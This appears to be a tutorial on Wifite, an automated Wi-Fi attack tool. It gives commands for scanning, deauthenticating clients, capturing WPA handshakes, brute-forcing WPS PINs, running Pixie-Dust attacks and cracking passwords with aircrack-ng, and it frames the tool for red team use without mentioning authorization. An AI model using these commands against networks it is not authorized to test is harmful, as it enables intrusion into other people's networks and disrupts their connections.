# Wifite – Automated Wireless Attack Tool  

## Introduction  
**Wifite** is an automated penetration testing tool for **wireless networks**, designed to simplify Wi-Fi attacks by integrating multiple tools like **Aircrack-ng, Reaver, Bully, and Cowpatty** into a single script. It automates **network scanning, handshake capturing, WPS attacks**, and **brute-force attempts**, making it a powerful option for red team operations.  

---  

## Installation  

### Linux (Debian/Ubuntu/Kali)  
```bash
sudo apt update && sudo apt install wifite -y
```  

### Arch Linux  
```bash
sudo pacman -S wifite
```  

### Manual Installation (Latest Version)  
```bash
git clone https://github.com/derv82/wifite2.git
cd wifite2
sudo python3 setup.py install
```  

---  

## Usage  

### Basic Scan for Available Networks  
```bash
sudo wifite --scan
```
**Explanation:**  
- This command scans for nearby wireless networks and lists available targets.  

### Automated Attack Against All Vulnerable Networks  
```bash
sudo wifite --all
```
**Explanation:**  
- Automatically attacks **all detected vulnerable networks**, including WEP, WPA, and WPS-enabled routers.  

### Targeting a Specific Network  
```bash
sudo wifite --bssid XX:XX:XX:XX:XX:XX --channel 6
```
**Explanation:**  
- `--bssid` → Target **BSSID** (replace with actual MAC address).  
- `--channel` → Defines the **Wi-Fi channel** to focus on.  

---  

## WPA/WPA2 Handshake Capture  

Wifite can **capture WPA/WPA2 handshakes** for offline password cracking with `Aircrack-ng` or `Hashcat`.  

```bash
sudo wifite --wpa
```
**Process:**  
1. Deauthenticates clients to force a re-connection.  
2. Captures the **WPA handshake**.  
3. Saves it for offline cracking with tools like **Hashcat** or **John the Ripper**.  

---  

## WPS Attacks (Reaver & Bully Integration)  

Wifite supports **WPS PIN brute-force attacks** using **Reaver** and **Bully**.  

```bash
sudo wifite --wps
```
**Explanation:**  
- If a router has **WPS enabled**, Wifite attempts to brute-force the **WPS PIN** to retrieve the Wi-Fi password.  

For **Pixie-Dust attack** (offline WPS exploitation), use:  
```bash
sudo wifite --wps --pixie
```  

---  

## Cracking WPA Handshake with Aircrack-ng  

Once Wifite captures a WPA handshake, you can crack it using a dictionary attack:  

```bash
aircrack-ng -w wordlist.txt -b XX:XX:XX:XX:XX:XX handshake.cap
```
**Explanation:**  
- `-w wordlist.txt` → Specifies a wordlist (e.g., `rockyou.txt`).  
- `-b XX:XX:XX:XX:XX:XX` → BSSID of the target network.  
- `handshake.cap` → The captured handshake file.  

---  

## Additional Features  

- Supports **PMKID attacks** to extract hashes from WPA2 networks.  
- Can **auto-select the best attack method** based on the target.  
- Works with **external Wi-Fi adapters** in **monitor mode**.  

---  

## References  
- [Official Wifite GitHub Repository](https://github.com/derv82/wifite2)  
- [Kali Linux Wifite Documentation](https://www.kali.org/tools/wifite/)  
